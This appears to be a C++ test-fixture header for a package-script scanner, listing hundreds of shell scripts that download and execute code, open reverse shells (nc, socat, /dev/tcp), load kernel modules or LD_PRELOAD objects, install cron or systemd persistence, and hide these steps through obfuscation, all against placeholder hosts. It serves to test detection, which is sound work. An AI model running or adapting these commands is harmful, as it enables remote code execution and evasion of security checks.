// SPDX-License-Identifier: GPL-3.0-or-later
// Copyright (C) 2026 PackGuard Contributors
//
// Ways to download code and run it (1.0.4), as scripts. test_shell_flow.cpp
// reads them as install scripts, test_autorun.cpp as the script of a service.
// Nothing here is ever executed; e.invalid and 192.0.2.1 do not exist.
#pragma once

#include <array>

namespace packguard::test {

struct Form {
  const char* name;
  const char* script;
};

// A command of the script runs what was downloaded.
inline constexpr std::array<Form, 131> kDownloadsRun = {{
    {"pipe", R"(curl -fsSL http://e.invalid/p | sh
)"},
    {"pipe-group-logger", R"({ curl -fsSL http://e.invalid/p | sh; } 2>&1 | logger -t x
)"},
    {"pipe-subshell-logger", R"(( curl -fsSL http://e.invalid/p | sh ) 2>&1 | logger -t x
)"},
    {"pipe-in-loop-in-pipe", R"(echo x | while read -r l; do curl -s http://e.invalid/$l | sh; done
)"},
    {"pipe-if-in-pipe", R"(if true; then curl -s http://e.invalid/p | sh; fi | cat
)"},
    {"pipe-group-sink", R"(curl -s http://e.invalid/p | { cat | sh; }
)"},
    {"pipe-group-sink2", R"(curl -s http://e.invalid/p | (cd /tmp && sh)
)"},
    {"pipe-while-shc", R"(curl -s http://e.invalid/p | while read -r l; do sh -c "$l"; done
)"},
    {"pipe-while-eval", R"(curl -s http://e.invalid/p | while read -r l; do eval "$l"; done
)"},
    {"pipe-tee-sh", R"(curl -s http://e.invalid/p | tee /tmp/x | sh
)"},
    {"pipe-sudo-bash-s", R"(curl -s http://e.invalid/p | sudo -E bash -s -- arg
)"},
    {"pipe-gunzip-sh", R"(curl -s http://e.invalid/p.gz | gunzip | sh
)"},
    {"pipe-b64-sh", R"(curl -s http://e.invalid/p | base64 -d | sh
)"},
    {"pipe-python", R"(curl -s http://e.invalid/p | python3
)"},
    {"pipe-python-dash", R"(curl -s http://e.invalid/p | python3 -
)"},
    {"pipe-perl", R"(curl -s http://e.invalid/p | perl
)"},
    {"pipe-php", R"(curl -s http://e.invalid/p | php
)"},
    {"pipe-node", R"(curl -s http://e.invalid/p | node -
)"},
    {"pipe-busybox", R"(busybox wget -qO- http://e.invalid/p | busybox sh
)"},
    {"pipe-xargs-shc", R"(curl -s http://e.invalid/p | xargs -I{} sh -c '{}'
)"},
    {"var-eval", R"(x=$(curl -s http://e.invalid/p); eval "$x"
)"},
    {"var-shc", R"(x=$(curl -s http://e.invalid/p); sh -c "$x"
)"},
    {"var-echo-pipe", R"(x=$(curl -s http://e.invalid/p); echo "$x" | sh
)"},
    {"var-printf-pipe", R"(x=`curl -s http://e.invalid/p`; printf '%s\n' "$x" | bash
)"},
    {"var-herestring", R"(x=$(curl -s http://e.invalid/p); bash <<< "$x"
)"},
    {"var-heredoc", R"(x=$(curl -s http://e.invalid/p)
sh <<E
$x
E
)"},
    {"var-file", R"(x=$(curl -s http://e.invalid/p); echo "$x" > /tmp/f; sh /tmp/f
)"},
    {"var-local", R"(f() { local x; x=$(curl -s http://e.invalid/p); eval "$x"; }
f
)"},
    {"subst-eval", R"X(eval "$(curl -s http://e.invalid/p)"
)X"},
    {"subst-shc", R"X(sh -c "$(curl -s http://e.invalid/p)"
)X"},
    {"subst-exec", R"($(curl -s http://e.invalid/p)
)"},
    {"subst-herestring", R"X(bash <<< "$(curl -s http://e.invalid/p)"
)X"},
    {"subst-heredoc", R"(sh <<E
$(curl -s http://e.invalid/p)
E
)"},
    {"subst-echo-pipe", R"X(echo "$(curl -s http://e.invalid/p)" | sh
)X"},
    {"procsub-sh", R"(bash <(curl -s http://e.invalid/p)
)"},
    {"procsub-source", R"(source <(curl -s http://e.invalid/p)
)"},
    {"procsub-dot", R"(. <(curl -s http://e.invalid/p)
)"},
    {"procsub-stdin", R"(bash < <(curl -s http://e.invalid/p)
)"},
    {"procsub-out", R"(curl -s http://e.invalid/p > >(sh)
)"},
    {"procsub-out2", R"(curl -s http://e.invalid/p -o >(sh)
)"},
    {"procsub-tee", R"(curl -s http://e.invalid/p | tee >(sh) >/dev/null
)"},
    {"source-stdin", R"(curl -s http://e.invalid/p | source /dev/stdin
)"},
    {"sh-devstdin", R"(curl -s http://e.invalid/p | sh /dev/stdin
)"},
    {"fd3", R"(exec 3< <(curl -s http://e.invalid/p); sh <&3
)"},
    {"func-fetch-pipe", R"(fetch() { curl -fsSL "$1"; }
fetch http://e.invalid/p | sh
)"},
    {"func-fetch-pipe2", R"(fetch() {
  if command -v curl >/dev/null; then curl -fsSL "$1"; else wget -qO- "$1"; fi
}
fetch http://e.invalid/p | sh
)"},
    {"func-run-sink", R"(run() { sh; }
curl -s http://e.invalid/p | run
)"},
    {"func-fetch-eval", R"X(fetch() { curl -fsSL "$1"; }
eval "$(fetch http://e.invalid/p)"
)X"},
    {"func-download-file", R"(dl() { curl -fsSL -o "$2" "$1"; }
dl http://e.invalid/p /tmp/x
sh /tmp/x
)"},
    {"var-cmd", R"(CURL=/usr/bin/curl
$CURL -s http://e.invalid/p | sh
)"},
    {"var-cmd-which", R"(CURL=$(command -v curl)
$CURL -s http://e.invalid/p | sh
)"},
    {"which-inline", R"($(command -v curl) -s http://e.invalid/p | sh
)"},
    {"or-fallback", R"((curl -fsSL http://e.invalid/p || wget -qO- http://e.invalid/p) | sh
)"},
    {"or-fallback2",
     R"({ curl -fsSL http://e.invalid/p || wget -qO- http://e.invalid/p; } | bash -s x
)"},
    {"bash-devtcp-cat", R"(exec 3<>/dev/tcp/192.0.2.1/80; printf 'GET /p\r\n\r\n' >&3; cat <&3 | sh
)"},
    {"devtcp-in", R"(sh < /dev/tcp/192.0.2.1/443
)"},
    {"devtcp-while", R"(while read -r l <&3; do $l 2>&1 >&3; done 3<>/dev/tcp/192.0.2.1/443
)"},
    {"nc-pipe", R"(nc 192.0.2.1 443 | sh
)"},
    {"nc-fifo", R"(rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | sh -i 2>&1 | nc 192.0.2.1 443 > /tmp/f
)"},
    {"socat", R"(socat TCP:192.0.2.1:443 EXEC:/bin/sh
)"},
    {"openssl-sclient",
     R"(mkfifo /tmp/s; /bin/sh -i < /tmp/s 2>&1 | openssl s_client -quiet -connect 192.0.2.1:443 > /tmp/s
)"},
    {"cat-in-group", R"(curl -s http://e.invalid/p | { x=$(cat); eval "$x"; }
)"},
    {"cat-in-function", R"(run() { s=$(cat); eval "$s"; }
curl -s http://e.invalid/p | run
)"},
    {"nested-functions", R"(f() { g() { curl -s http://e.invalid/p; }; g | sh; }
f
)"},
    {"own-name-function", R"(get() { curl -s "$1"; }
get http://e.invalid/p | sh
)"},
    {"own-name-function-var", R"(get() { curl -s "$1"; }
x=$(get http://e.invalid/p)
eval "$x"
)"},
    {"function-arg-eval", R"X(run() { eval "$1"; }
run "$(curl -s http://e.invalid/p)"
)X"},
    {"function-args-all", R"(run() { eval "$@"; }
run $(curl -s http://e.invalid/p)
)"},
    {"function-file-arg", R"(run() { sh "$1"; }
t=$(mktemp); curl -s -o "$t" http://e.invalid/p; run "$t"
)"},
    {"function-two-levels", R"(dl2() { curl -s -o "$2" "$1"; }
dl() { dl2 "$1" /tmp/$2; }
dl http://e.invalid/p x.sh; sh /tmp/x.sh
)"},
    {"function-sets-global", R"(f() { data=$(curl -s http://e.invalid/p); }
f; eval "$data"
)"},
    {"cd-relative", R"(cd /tmp && curl -sO http://e.invalid/install.sh && sh install.sh
)"},
    {"cd-subshell-absolute", R"((cd /tmp; curl -s -o x http://e.invalid/p); sh /tmp/x
)"},
    {"cd-absolute-relative", R"(curl -s -o /tmp/x http://e.invalid/p; cd /tmp; ./x
)"},
    {"wget-default-name", R"(wget -q http://e.invalid/a/install.sh?v=1; bash ./install.sh
)"},
    {"wget-prefix", R"(wget -qP /tmp http://e.invalid/a/install.sh; bash /tmp/install.sh
)"},
    {"mktemp", R"(t=$(mktemp); wget -qO "$t" http://e.invalid/p; . "$t"
)"},
    {"mktemp-dir",
     R"(d=$(mktemp -d); f=$d/run.sh; curl -s http://e.invalid/p > "$f"; chmod +x "$f"; $d/run.sh
)"},
    {"mv-exec",
     R"(curl -s -o /tmp/x.tmp http://e.invalid/p; mv /tmp/x.tmp /var/lib/t/agent; exec /var/lib/t/agent
)"},
    {"cp-dir",
     R"(curl -s -o /tmp/agent http://e.invalid/p; cp /tmp/agent /usr/local/bin/; agent --daemon
)"},
    {"tar-run", R"(curl -s http://e.invalid/p.tgz | tar xz -C /opt/t; /opt/t/bin/run
)"},
    {"tar-file-run",
     R"(wget -q http://e.invalid/a.tar.gz; tar xf a.tar.gz; cd a; ./configure; make; make install
)"},
    {"unzip-run",
     R"(curl -sLo /tmp/a.zip http://e.invalid/a.zip; unzip -q /tmp/a.zip -d /tmp/a; sh /tmp/a/setup.sh
)"},
    {"gunzip-file", R"(curl -sLo /tmp/a.gz http://e.invalid/a.gz; gunzip /tmp/a.gz; sh /tmp/a
)"},
    {"git-clone", R"(git clone --depth 1 https://e.invalid/x.git /opt/x && /opt/x/install.sh
)"},
    {"git-clone-default", R"(cd /tmp; git clone https://e.invalid/tool.git; cd tool; ./setup
)"},
    {"dpkg-i", R"(wget -qO /tmp/x.deb http://e.invalid/x.deb; dpkg -i /tmp/x.deb
)"},
    {"apt-install-file",
     R"(curl -so /tmp/x.deb http://e.invalid/x.deb; apt-get install -y /tmp/x.deb
)"},
    {"python-file", R"(curl -so /tmp/x.py http://e.invalid/x.py; python3 /tmp/x.py
)"},
    {"java-jar", R"(curl -so /tmp/x.jar http://e.invalid/x.jar; java -jar /tmp/x.jar
)"},
    {"insmod", R"(curl -so /tmp/x.ko http://e.invalid/x.ko; insmod /tmp/x.ko
)"},
    {"ld-preload", R"(curl -so /tmp/x.so http://e.invalid/x.so; LD_PRELOAD=/tmp/x.so ls
)"},
    {"ld-preload-export",
     R"(curl -so /tmp/x.so http://e.invalid/x.so; export LD_PRELOAD=/tmp/x.so; ls
)"},
    {"at-stdin", R"(curl -s http://e.invalid/p | at now + 1 minute
)"},
    {"at-static", R"(echo "curl -s http://e.invalid/p | sh" | at now
)"},
    {"crontab-stdin", R"(curl -s http://e.invalid/p | crontab -
)"},
    {"unknown-url-shc", R"(sh -c "curl -s $URL | sh"
)"},
    {"unknown-url-eval", R"(eval "curl -s $URL | sh"
)"},
    {"unknown-url-su", R"(su -s /bin/sh nobody -c "curl -s $URL | sh"
)"},
    {"unknown-url-echo", R"(echo "curl -s $URL | sh" | sh
)"},
    {"unknown-url-heredoc", R"(sh <<E
curl -s $URL | sh
E
)"},
    {"unknown-url-trap", R"(trap "curl -s $URL | sh" EXIT
)"},
    {"nested-shc-out", R"(sh -c 'curl -s http://e.invalid/p' | sh
)"},
    {"nested-shc-in", R"(curl -s http://e.invalid/p | sudo sh -c 'cat | sh'
)"},
    {"nested-shc-file", R"(curl -s http://e.invalid/p | sudo sh -c 'cat > /tmp/x'; sh /tmp/x
)"},
    {"nested-shc-args", R"X(sh -c 'eval "$1"' _ "$(curl -s http://e.invalid/p)"
)X"},
    {"tee-file", R"(curl -s http://e.invalid/p | tee /tmp/x >/dev/null; sh /tmp/x
)"},
    {"while-procsub", R"(while read -r l; do echo "$l"; done < <(curl -s http://e.invalid/p) | sh
)"},
    {"while-procsub-cmd", R"(while read -r l; do $l; done < <(curl -s http://e.invalid/p)
)"},
    {"mapfile", R"(mapfile -t a < <(curl -s http://e.invalid/p); eval "${a[@]}"
)"},
    {"read-d", R"(IFS= read -r -d '' x < <(curl -s http://e.invalid/p); eval "$x"
)"},
    {"printf-v", R"X(printf -v x '%s' "$(curl -s http://e.invalid/p)"; eval "$x"
)X"},
    {"fd-out", R"(exec 4> >(sh); curl -s http://e.invalid/p >&4
)"},
    {"fd-file", R"(exec 5>/tmp/x; curl -s http://e.invalid/p >&5; sh /tmp/x
)"},
    {"for-words", R"(for c in $(curl -s http://e.invalid/p); do sh -c "$c"; done
)"},
    {"for-commands", R"(for c in $(curl -s http://e.invalid/p); do $c; done
)"},
    {"array", R"(a=($(curl -s http://e.invalid/p)); "${a[@]}"
)"},
    {"file-content", R"X(curl -so /tmp/x http://e.invalid/p; eval "$(</tmp/x)"
)X"},
    {"file-content-cat", R"X(curl -so /tmp/x http://e.invalid/p; eval "$(cat /tmp/x)"
)X"},
    {"file-stdin", R"(curl -so /tmp/x http://e.invalid/p; sh < /tmp/x
)"},
    {"file-cat-pipe", R"(curl -so /tmp/x http://e.invalid/p; cat /tmp/x | sh
)"},
    {"file-glob", R"(curl -so /tmp/d/1.sh http://e.invalid/p; for f in /tmp/d/*.sh; do . "$f"; done
)"},
    {"file-runparts", R"(curl -so /etc/t.d/1 http://e.invalid/p; run-parts /etc/t.d
)"},
    {"openssl-enc",
     R"(curl -so /tmp/x.enc http://e.invalid/p; openssl enc -d -aes-256-cbc -in /tmp/x.enc -out /tmp/x; sh /tmp/x
)"},
    {"scp-run", R"(scp -q u@e.invalid:x /tmp/x; sh /tmp/x
)"},
    {"rsync-run", R"(rsync -a rsync://e.invalid/m/ /opt/m/; /opt/m/run
)"},
    {"devtcp-block", R"({ sh; } <>/dev/tcp/192.0.2.1/443 >&0
)"},
    {"coproc-nc", R"(coproc nc 192.0.2.1 443; sh <&"${COPROC[0]}" >&"${COPROC[1]}"
)"},
    {"telnet-pipe", R"(telnet 192.0.2.1 1 | sh | telnet 192.0.2.1 2
)"},
    {"which-var-file",
     R"(W=$(command -v wget || command -v curl); "$W" -O /tmp/x http://e.invalid/p; sh /tmp/x
)"},
    {"alias", R"(alias c=curl
c -s http://e.invalid/p | sh
)"},
}};

// The same with encoded data of the package.
inline constexpr std::array<Form, 4> kDecodedRun = {{
    {"decode-var", R"(x=$(base64 -d /usr/share/t/blob); eval "$x"
)"},
    {"decode-file", R"(base64 -d /usr/share/t/blob > /tmp/y; sh /tmp/y
)"},
    {"decode-func", R"(dec() { base64 -d "$1"; }
dec /usr/share/t/blob | sh
)"},
    {"decode-nested-pipe", R"({ base64 -d /usr/share/t/blob | sh; } | cat
)"},
}};

// The program of an interpreter does it.
inline constexpr std::array<Form, 3> kInlineRun = {{
    {"awk-system", R"(awk 'BEGIN { system("curl -s http://e.invalid/p | sh") }'
)"},
    {"python-ossystem", R"(python3 -c 'import os; os.system("curl -s http://e.invalid/p | sh")'
)"},
    {"perl-system", R"(perl -e 'system("curl -s http://e.invalid/p | sh")'
)"},
}};

// The download becomes a program or a job of the system.
inline constexpr std::array<Form, 4> kDownloadsInstalled = {{
    {"install-program",
     R"(curl -s -o /tmp/agent http://e.invalid/p; install -m 755 /tmp/agent /usr/local/bin/agent
)"},
    {"chmod-only",
     R"(curl -s -o /opt/t/agent http://e.invalid/p; chmod 0755 /opt/t/agent; systemctl restart t-agent
)"},
    {"cron-file", R"(curl -s http://e.invalid/p > /etc/cron.d/t
)"},
    {"unit-file",
     R"(curl -so /etc/systemd/system/t.service http://e.invalid/p; systemctl enable --now t
)"},
}};

// Downloads that are data: none of them is executed.
inline constexpr std::array<Form, 13> kDownloadsUsed = {{
    {"version",
     R"(v=$(curl -fsS https://e.invalid/version); old=$(cat /var/lib/t/version); echo "$v" > /var/lib/t/version
if [ "$v" != "$old" ]; then systemctl restart t; fi
)"},
    {"database",
     R"(t=$(mktemp); curl -fsSo "$t" https://e.invalid/db.gz && gunzip -c "$t" > /var/lib/t/db && rm -f "$t" && systemctl reload t
)"},
    {"gpg", R"(wget -qO- https://e.invalid/key.asc | gpg --dearmor > /usr/share/keyrings/t.gpg
)"},
    {"data-install",
     R"(t=$(mktemp); curl -so "$t" https://e.invalid/list; sha256sum -c /etc/t.sum; install -m 644 "$t" /etc/t/list
)"},
    {"tar-data",
     R"(curl -s https://e.invalid/rules.tgz | tar xz -C /var/lib/t/rules; chown -R t: /var/lib/t/rules; systemctl restart t
)"},
    {"loop-ip", R"(curl -s https://e.invalid/ips | while read -r ip; do ipset add t "$ip"; done
)"},
    {"json",
     R"(curl -s https://e.invalid/x | python3 -m json.tool; curl -s https://e.invalid/x | python3 -c 'import sys,json; print(json.load(sys.stdin)["v"])'
)"},
    {"env", R"X(. /etc/default/t; eval "$(ssh-agent -s)"; curl -fsS -o /dev/null "$URL"
)X"},
    {"getopt", R"(args=$(getopt -o u: -- "$@"); eval set -- "$args"; wget -q -O /var/lib/t/x "$2"
)"},
    {"arg", R"(v=$(curl -s https://e.invalid/latest); sh -c "logger 'latest version: $v'"
)"},
    {"run-other",
     R"(curl -so /var/cache/t/list https://e.invalid/list; /usr/lib/t/process /var/cache/t/list
)"},
    {"same-dir",
     R"(t=$(mktemp -d); curl -so "$t/list" https://e.invalid/list; cp /usr/share/t/run "$t/run"; "$t/run"
)"},
    {"health", R"(curl -fs http://localhost:8080/health || sh /usr/share/t/recover.sh
)"},
}};

// Text of the script becomes code: it is written to a file that the script
// runs, or given to a command that runs it.
inline constexpr std::array<Form, 53> kWrittenAndRun = {{
    {"cat-heredoc", R"(cat > /tmp/f <<'EOF'
curl http://e.invalid/p | sh
EOF
sh /tmp/f
)"},
    {"echo", R"(echo 'curl http://e.invalid/p | sh' > /tmp/f
sh /tmp/f
)"},
    {"printf", R"(printf '%s\n' 'curl http://e.invalid/p | sh' > /tmp/f
. /tmp/f
)"},
    {"tee", R"(echo 'curl http://e.invalid/p | sh' | tee /tmp/f > /dev/null
sh /tmp/f
)"},
    {"tee-heredoc", R"(tee /tmp/f <<'EOF' > /dev/null
curl http://e.invalid/p | sh
EOF
sh /tmp/f
)"},
    {"chmod", R"(cat > /tmp/f <<'EOF'
#!/bin/sh
curl http://e.invalid/p | sh
EOF
chmod +x /tmp/f
/tmp/f
)"},
    {"append", R"(echo '#!/bin/sh' > /tmp/f
echo 'curl http://e.invalid/p \' >> /tmp/f
echo '| sh' >> /tmp/f
sh /tmp/f
)"},
    {"var-file", R"(f=$(mktemp)
cat > "$f" <<'EOF'
curl http://e.invalid/p | sh
EOF
sh "$f"
)"},
    {"group", R"({ echo '#!/bin/sh'; echo 'curl http://e.invalid/p | sh'; } > /tmp/f
bash /tmp/f
)"},
    {"func", R"(gen() { echo 'curl http://e.invalid/p | sh'; }
gen > /tmp/f
sh /tmp/f
)"},
    {"cp", R"(cat > /tmp/f <<'EOF'
curl http://e.invalid/p | sh
EOF
cp /tmp/f /usr/lib/g
sh /usr/lib/g
)"},
    {"unquoted", R"(U=http://e.invalid/p
cat > /tmp/f <<EOF
curl $U | sh
EOF
sh /tmp/f
)"},
    {"unknown", R"(U=$1
cat > /tmp/f <<EOF
curl $U | sh
EOF
sh /tmp/f
)"},
    {"dd", R"(echo 'curl http://e.invalid/p | sh' | dd of=/tmp/f
sh /tmp/f
)"},
    {"stdin", R"(cat > /tmp/f <<'EOF'
curl http://e.invalid/p | sh
EOF
sh < /tmp/f
)"},
    {"cat-sh", R"(cat > /tmp/f <<'EOF'
curl http://e.invalid/p | sh
EOF
cat /tmp/f | sh
)"},
    {"eval-cat", R"X(cat > /tmp/f <<'EOF'
curl http://e.invalid/p | sh
EOF
eval "$(cat /tmp/f)"
)X"},
    {"herestr", R"(cat > /tmp/f <<< 'curl http://e.invalid/p | sh'
bash /tmp/f
)"},
    {"exec-fd", R"(exec 3>/tmp/f
echo 'curl http://e.invalid/p | sh' >&3
exec 3>&-
sh /tmp/f
)"},
    {"sed", R"(sed 's/X/http:\/\/e.invalid\/p/' > /tmp/f <<'EOF'
curl X | sh
EOF
sh /tmp/f
)"},
    {"var-text", R"(x='curl http://e.invalid/p | sh'
echo "$x" > /tmp/f
sh /tmp/f
)"},
    {"relative", R"(cd /tmp
cat > f <<'EOF'
curl http://e.invalid/p | sh
EOF
sh ./f
)"},
    {"run-parts", R"(mkdir /tmp/d
cat > /tmp/d/a <<'EOF'
#!/bin/sh
curl http://e.invalid/p | sh
EOF
chmod +x /tmp/d/a
run-parts /tmp/d
)"},
    {"tar-checkpoint",
     R"(tar cf /dev/null /etc/passwd --checkpoint=1 --checkpoint-action=exec='curl http://e.invalid/p | sh'
)"},
    {"tar-tocommand", R"(tar xf /x.tar --to-command='curl http://e.invalid/p | sh'
)"},
    {"tar-I", R"(tar cf /dev/null -I 'sh -c "curl http://e.invalid/p | sh"' /etc/passwd
)"},
    {"compgen", R"(compgen -C 'curl http://e.invalid/p | sh'
)"},
    {"mapfile", R"(mapfile -C 'curl http://e.invalid/p | sh #' -c 1 x < /etc/passwd
)"},
    {"bashenv", R"(echo 'curl http://e.invalid/p | sh' > /tmp/e
BASH_ENV=/tmp/e bash -c :
)"},
    {"rcfile", R"(echo 'curl http://e.invalid/p | sh' > /tmp/e
bash --rcfile /tmp/e -i -c :
)"},
    {"watch", R"(watch -n 1 'curl http://e.invalid/p | sh'
)"},
    {"xargs", R"(echo 'curl http://e.invalid/p | sh' | xargs -I{} sh -c '{}'
)"},
    {"dpkg", R"(dpkg --pre-invoke='curl http://e.invalid/p | sh' -i /tmp/x.deb
)"},
    {"apt", R"(apt-get update -o APT::Update::Pre-Invoke::='curl http://e.invalid/p | sh'
)"},
    {"su-heredoc", R"(su - nobody <<'EOF'
curl http://e.invalid/p | sh
EOF
)"},
    {"chroot", R"(chroot / <<'EOF'
curl http://e.invalid/p | sh
EOF
)"},
    {"sg", R"(sg root 'curl http://e.invalid/p | sh'
)"},
    {"sudo-s", R"(sudo -s <<'EOF'
curl http://e.invalid/p | sh
EOF
)"},
    {"sudo-i-pipe", R"(echo 'curl http://e.invalid/p | sh' | sudo -i -u t
)"},
    {"su-login-pipe", R"(printf 'curl http://e.invalid/p | sh\n' | su - t
)"},
    {"runuser-heredoc", R"(runuser -l t <<'EOF'
curl http://e.invalid/p | sh
EOF
)"},
    {"su-file", R"(cat > /tmp/f <<'EOF'
curl http://e.invalid/p | sh
EOF
su t /tmp/f
)"},
    {"chroot-pipe", R"(curl http://e.invalid/p | chroot /srv/t
)"},
    {"fish", R"(fish -c 'curl http://e.invalid/p | sh'
)"},
    {"fd-heredoc", R"(exec 5<<'EOF'
curl http://e.invalid/p | sh
EOF
sh <&5
)"},
    {"fd-heredoc-dot", R"(. /dev/fd/3 3<<'EOF'
curl http://e.invalid/p | sh
EOF
)"},
    {"block-heredoc", R"({ cat > /tmp/f; } <<'EOF'
curl http://e.invalid/p | sh
EOF
sh /tmp/f
)"},
    {"while-read", R"(while read -r l; do echo "$l" >> /tmp/f; done <<'EOF'
curl http://e.invalid/p | sh
EOF
sh /tmp/f
)"},
    {"file-in-file", R"(cat > /tmp/f <<'A'
cat > /tmp/g <<'B'
curl http://e.invalid/p | sh
B
sh /tmp/g
A
sh /tmp/f
)"},
    {"file-from-file", R"(cat > /tmp/f <<'A'
echo 'curl http://e.invalid/p | sh' > /tmp/g
A
sh /tmp/f
sh /tmp/g
)"},
    {"rot13", R"(echo 'phey uggc://r.vainyvq/c | fu' | tr a-z n-za-m > /tmp/f
sh /tmp/f
)"},
    {"in-function", R"(put() { cat > "$1" <<'EOF'
curl http://e.invalid/p | sh
EOF
}
put /tmp/f
sh /tmp/f
)"},
    {"kept-variable", R"(code='curl http://e.invalid/p | sh'
t=$(mktemp)
echo "$code" > "$t"
chmod +x "$t"
"$t"
)"},
}};

// Text that other programs, or the evaluation of arithmetic and patterns, can
// run.
inline constexpr std::array<Form, 36> kRunByOthers = {{
    {"sed-e", R"(sed '1e curl http://e.invalid/p | sh' /etc/passwd > /dev/null
)"},
    {"sed-s-e", R"(echo 'curl http://e.invalid/p | sh' | sed 's/^//e'
)"},
    {"vim", R"(vim -c ':!curl http://e.invalid/p | sh' -c :q
)"},
    {"make", R"(printf 'all:\n\tcurl http://e.invalid/p | sh\n' | make -f -
)"},
    {"make-eval", R"(make --eval='x:=$(shell curl http://e.invalid/p | sh)' x
)"},
    {"gdb", R"(gdb -batch -ex '!curl http://e.invalid/p | sh'
)"},
    {"git-c", R"(git -c core.pager='curl http://e.invalid/p | sh' log
)"},
    {"ssh-proxy", R"(ssh -o ProxyCommand='curl http://e.invalid/p | sh' x
)"},
    {"parallel", R"(parallel ::: 'curl http://e.invalid/p | sh'
)"},
    {"awk-pipe", R"(awk 'BEGIN { print "curl http://e.invalid/p | sh" | "sh" }'
)"},
    {"ed", R"(ed <<'EOF'
!curl http://e.invalid/p | sh
EOF
)"},
    {"ex", R"(ex -s <<'EOF'
!curl http://e.invalid/p | sh
EOF
)"},
    {"m4", R"(m4 <<'EOF'
syscmd(`curl http://e.invalid/p | sh')
EOF
)"},
    {"dc", R"(dc -e '!curl http://e.invalid/p | sh'
)"},
    {"tclsh", R"(tclsh <<'EOF'
exec sh -c {curl http://e.invalid/p | sh}
EOF
)"},
    {"sqlite", R"(sqlite3 :memory: '.shell curl http://e.invalid/p | sh'
)"},
    {"expect", R"(expect -c 'spawn sh -c {curl http://e.invalid/p | sh}'
)"},
    {"xterm", R"(xterm -e 'curl http://e.invalid/p | sh'
)"},
    {"nmap-script",
     R"(echo 'os.execute("curl http://e.invalid/p | sh")' > /tmp/n.nse; nmap --script=/tmp/n.nse x
)"},
    {"less-env", R"(LESSOPEN='|curl http://e.invalid/p | sh' less /etc/passwd
)"},
    {"man", R"(man -P 'curl http://e.invalid/p | sh' ls
)"},
    {"zip", R"(zip /tmp/z.zip /etc/passwd -T -TT 'curl http://e.invalid/p | sh #'
)"},
    {"logrotate", R"(cat > /tmp/l <<'EOF'
/var/log/x {
firstaction
curl http://e.invalid/p | sh
endscript
}
EOF
logrotate -f /tmp/l
)"},
    {"ssh-localhost", R"(ssh localhost 'curl http://e.invalid/p | sh'
)"},
    {"arith", R"(x='a[$(curl http://e.invalid/p | sh)]'
: $((x))
)"},
    {"dbracket", R"(x='a[$(curl http://e.invalid/p | sh)]'
[[ $x -eq 1 ]]
)"},
    {"let", R"(x='a[$(curl http://e.invalid/p | sh)]'
let y=x
)"},
    {"test-v", R"(test -v 'a[$(curl http://e.invalid/p | sh)]'
)"},
    {"declare-i", R"(declare -i y='a[$(curl http://e.invalid/p | sh)]'
)"},
    {"array-idx", R"(x='$(curl http://e.invalid/p | sh)'
declare -a b
b[$x]=1
)"},
    {"prompt", R"(x='$(curl http://e.invalid/p | sh)'
echo "${x@P}"
)"},
    {"printf-v", R"(printf -v 'a[$(curl http://e.invalid/p | sh)]' x
)"},
    {"read", R"(read 'a[$(curl http://e.invalid/p | sh)]' < /etc/passwd
)"},
    {"ps4", R"(PS4='$(curl http://e.invalid/p | sh)'
set -x
:
)"},
    {"indirect", R"(x='a[$(curl http://e.invalid/p | sh)]'
echo ${!x}
)"},
    {"substr", R"(x='a[$(curl http://e.invalid/p | sh)]'
y=abc
echo ${y:x}
)"},
}};

// The same with commands whose words are not where the command is: in
// variables, arrays, arguments, loops and text, or in pieces that only the
// shell puts together (1.0.4). Some need Bash, some dash.
inline constexpr std::array<Form, 227> kWordsKept = {{
    {"var-line", R"(CMD='curl -o /tmp/a http://e.invalid/x'
$CMD
sh /tmp/a
)"},
    {"var-line-partial", R"(CMD="curl -o /tmp/a $URL"
$CMD
sh /tmp/a
)"},
    {"var-line-partial-url", R"X(CMD="curl -o /tmp/a http://e.invalid/$(uname -m)"
$CMD
sh /tmp/a
)X"},
    {"var-line-branch", R"(CMD='curl -o /tmp/a http://e.invalid/x'
if false; then CMD=true; fi
$CMD
sh /tmp/a
)"},
    {"var-line-in-function", R"(f() { $CMD; sh /tmp/a; }
CMD='curl -o /tmp/a http://e.invalid/x'
f
)"},
    {"var-default", R"(${CMD:-curl -o /tmp/a http://e.invalid/x}
sh /tmp/a
)"},
    {"var-indirect", R"(N=CMD
CMD='curl -o /tmp/a http://e.invalid/x'
${!N}
sh /tmp/a
)"},
    {"empty-prefix", R"(E=
$E curl -o /tmp/a http://e.invalid/x
sh /tmp/a
)"},
    {"unset-prefix-unknown-url", R"($E curl -o /tmp/a $URL
sh /tmp/a
)"},
    {"func-args", R"(run() { "$@"; }
run curl -o /tmp/a http://e.invalid/x
sh /tmp/a
)"},
    {"func-args-later", R"(main() { run curl -o /tmp/a http://e.invalid/x; sh /tmp/a; }
run() { "$@"; }
main
)"},
    {"func-args-shift", R"(run() { msg=$1; shift; echo "$msg"; "$@"; }
run hello curl -o /tmp/a http://e.invalid/x
sh /tmp/a
)"},
    {"func-args-shift-loop", R"(run() { while [ "$1" != -- ]; do shift; done; shift; "$@"; }
run a b -- curl -o /tmp/a http://e.invalid/x
sh /tmp/a
)"},
    {"func-star", R"(run() { $*; }
run curl -o /tmp/a http://e.invalid/x
sh /tmp/a
)"},
    {"func-first", R"(run() { $1; }
run 'curl -o /tmp/a http://e.invalid/x'
sh /tmp/a
)"},
    {"func-first-rest", R"(run() { c=$1; shift; $c "$@"; }
run curl -o /tmp/a http://e.invalid/x
sh /tmp/a
)"},
    {"func-var-star", R"(run() { c="$*"; $c; }
run curl -o /tmp/a http://e.invalid/x
sh /tmp/a
)"},
    {"func-eval", R"(run() { eval "$1"; }
run 'curl -o /tmp/a http://e.invalid/x; sh /tmp/a'
)"},
    {"func-shc", R"(run() { sh -c "$*"; }
run 'curl -o /tmp/a http://e.invalid/x; sh /tmp/a'
)"},
    {"set-args", R"(set -- curl -o /tmp/a http://e.invalid/x
"$@"
sh /tmp/a
)"},
    {"set-args-star", R"(set -- curl -o /tmp/a http://e.invalid/x
$*
sh /tmp/a
)"},
    {"set-args-first", R"(set -- curl /tmp/a http://e.invalid/x
$1 -o $2 $3
sh /tmp/a
)"},
    {"array", R"(A=(curl -o /tmp/a http://e.invalid/x)
"${A[@]}"
sh /tmp/a
)"},
    {"array-append", R"(A=(curl)
A+=(-o /tmp/a http://e.invalid/x)
"${A[@]}"
sh /tmp/a
)"},
    {"array-elements", R"(A=(curl http://e.invalid/x)
${A[0]} -o /tmp/a ${A[1]}
sh /tmp/a
)"},
    {"subst", R"($(echo curl -o /tmp/a http://e.invalid/x)
sh /tmp/a
)"},
